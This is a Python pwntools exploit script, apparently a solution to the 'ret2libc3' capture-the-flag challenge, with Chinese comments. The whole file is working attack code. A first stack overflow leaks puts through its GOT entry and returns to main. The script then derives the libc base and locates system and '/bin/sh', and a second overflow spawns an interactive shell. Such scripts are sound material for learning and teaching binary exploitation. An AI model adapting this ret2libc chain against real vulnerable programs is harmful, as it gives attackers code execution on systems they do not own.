from pwn import *
import os

context.binary = elf = ELF("./ret2libc3", checksec=False)
context.arch = "i386"
context.os = "linux"
context.log_level = "info"

offset = 112
reentry_offset = 104
puts_plt = elf.plt["puts"]
puts_got = elf.got["puts"]
main_addr = elf.symbols["main"]

io = process(elf.path)

# 获取进程加载的 libc。
libc_path = next(
    (
        path
        for path in io.libs()
        if os.path.basename(path).startswith(("libc.so", "libc-"))
    ),
    None,
)
if libc_path is None:
    io.close()
    raise RuntimeError("未找到进程加载的 libc")
libc = ELF(libc_path, checksec=False)
log.info(f"libc: {libc_path}")

# 泄露 puts 地址并返回 main。
stage1 = flat(
    b"A" * offset,
    puts_plt,
    main_addr,
    puts_got,
)
io.sendlineafter(b"Can you find it !?", stage1)

# 用 main 的提示截取泄露内容。
leak_marker = b"No surprise anymore, system disappeard QQ.\n"
leak_output = io.recvuntil(leak_marker)
leak_bytes = leak_output[:-len(leak_marker)]
if len(leak_bytes) < 4:
    io.close()
    raise RuntimeError(f"puts 泄露长度不足：{leak_bytes!r}")
puts_leak = u32(leak_bytes[:4])
log.info(f"puts: {hex(puts_leak)}")

libc.address = puts_leak - libc.sym["puts"]
system_addr = libc.sym["system"]
exit_addr = libc.sym["exit"]
ret_addr = 0x08048700
binsh_addr = next(libc.search(b"/bin/sh\x00"))
log.info(f"libc base: {hex(libc.address)}")
log.info(f"system:    {hex(system_addr)}")
log.info(f"/bin/sh:   {hex(binsh_addr)}")

# 对齐栈后调用 system。
stage2 = flat(
    b"A" * reentry_offset,
    ret_addr,
    system_addr,
    exit_addr,
    binsh_addr,
)
io.sendlineafter(b"Can you find it !?", stage2)
io.interactive()


